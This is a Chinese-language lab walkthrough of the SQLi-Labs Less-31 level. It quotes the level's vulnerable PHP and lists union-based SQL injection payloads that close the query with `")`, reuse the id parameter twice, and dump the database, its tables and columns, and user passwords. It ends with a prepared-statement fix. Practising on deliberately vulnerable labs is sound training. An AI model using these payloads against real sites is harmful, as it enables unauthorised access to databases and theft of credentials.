# SQLi-Labs Less-31 双参数括号双引号注入 通关笔记

> L31 = L30 加了一层括号。
>
> 闭合从 `"` 变成 `")`。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-31 (Protection with WAF - Twist) |
| 地址 | `http://localhost/sqli-labs/Less-31/` |
| 闭合 | **`")`** |
| 回显位 | ✅ 有 |

---

## 二、后台代码

```php
$id = $_GET['id'];
$id = '"'.$id.'"';
$sql = "SELECT * FROM users WHERE id= ($id) LIMIT 0,1";
```

**等价于：**

```sql
SELECT * FROM users WHERE id= ("$id") LIMIT 0,1
```

**闭合符 = `")`**

---

## 三、我的解题步骤

### 步骤 1：确认闭合

```
?id=1
```

**返回 Dumb。**

```
?id=1")
```

**实测：报语法错。**

**因为只补 `"` 不够，括号还差一个。**

```
?id=1") -- 
```

**恢复正常。**

### 步骤 2：union 注入

```
?id=-1") union select 1,0x41424344,3 -- 
```

**实测：页面出现 `ABCD`。**

### 步骤 3：双参数写法

```
?id=1&id=-1") union select 1,0x41424344,3 -- 
```

**同样有效。**

### 步骤 4：爆库

```
?id=-1") union select 1,database(),3 -- 
```

**返回：**

```
security
```

### 步骤 5：爆表字段数据

```
?id=-1") union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
```

```
?id=-1") union select 1,group_concat(column_name),3
from information_schema.columns
where table_name='users' and table_schema=database() -- 
```

```
?id=-1") union select 1,group_concat(username,0x3a,password),3 from users -- 
```

---

## 四、原理分析

### 4.1 三个字符要配对

```sql
WHERE id= ("1") ...
          └┬┘└┬┘
        双引号 括号
```

**`"` 关字符串，`)` 关括号，`-- ` 注释掉剩下的。**

### 4.2 和 L30 的对比

| | L30 | **L31** |
| --- | --- | --- |
| 后台 | `id="$id"` | `id=("$id")` |
| 闭合 | `"` | **`")`** |

**只差一个括号。**

---

## 五、踩坑

### 坑 1：只写 `"`

**括号没闭合 → 报错。**

### 坑 2：写 `')`

**这关是双引号，不是单引号。**

### 坑 3：`-- ` 的空格

**用 `--+` 或 `--%20`。**

---

## 六、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `")` |
| 双参数 | 可用 |
| 结果 | `security` + 全表数据 |

**一句话**：

> **L31 就是 L30 多一个括号——闭合写全 `")`。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
